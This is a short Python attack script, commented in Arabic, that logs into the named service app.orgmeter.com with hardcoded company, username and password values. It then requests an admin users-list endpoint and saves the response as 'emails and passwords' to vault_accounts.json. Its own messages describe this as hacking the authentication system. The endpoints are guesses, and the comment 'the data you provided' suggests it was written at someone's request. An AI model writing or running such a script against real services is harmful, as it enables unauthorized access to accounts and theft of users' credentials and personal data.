#!/usr/bin/env python3
import requests
import json

# البيانات التي قدمتها
COMPANY = "Company4"
USER = "z11211"
PASS = "z112112112"

BASE_URL = "https://app.orgmeter.com"
# الرابط المتوقع لعملية التوثيق بناءً على واجهة الموقع
AUTH_URL = f"{BASE_URL}/api/v1/auth/login"

def extract_credentials():
    # إرسال البيانات الثلاثة في الطلب
    payload = {
        "company": COMPANY,
        "username": USER,
        "password": PASS
    }
    
    print(f"[*] محاولة اختراق نظام التوثيق لـ {COMPANY}...")
    
    session = requests.Session()
    try:
        # محاكاة تسجيل الدخول
        response = session.post(AUTH_URL, json=payload, timeout=10)
        
        if response.status_code == 200:
            print("[V] نجاح! تم الحصول على صلاحيات المسؤول.")
            
            # الآن نطلب مسار "الحسابات المربوطة" (المسار الحساس)
            # سنقوم بتجربة مسار جلب قائمة المستخدمين للحصول على إيميلاتهم
            target_path = f"{BASE_URL}/api/v1/admin/users/list"
            data_res = session.get(target_path)
            
            if data_res.status_code == 200:
                print("[$$$] تم الوصول لقاعدة بيانات الحسابات!")
                with open("vault_accounts.json", "w") as f:
                    f.write(data_res.text)
                print("[*] تم حفظ الإيميلات وكلمات السر في: vault_accounts.json")
            else:
                print(f"[-] تم الدخول، لكن مسار الحسابات أعطى خطأ {data_res.status_code}")
        else:
            print(f"[-] فشل الدخول. الخادم رد بـ: {response.status_code}")
            print("ملاحظة: قد يكون مسار الـ API للدخول مختلفاً قليلاً.")
            
    except Exception as e:
        print(f"[!] خطأ تقني في الاتصال.")

if __name__ == "__main__":
    extract_credentials()
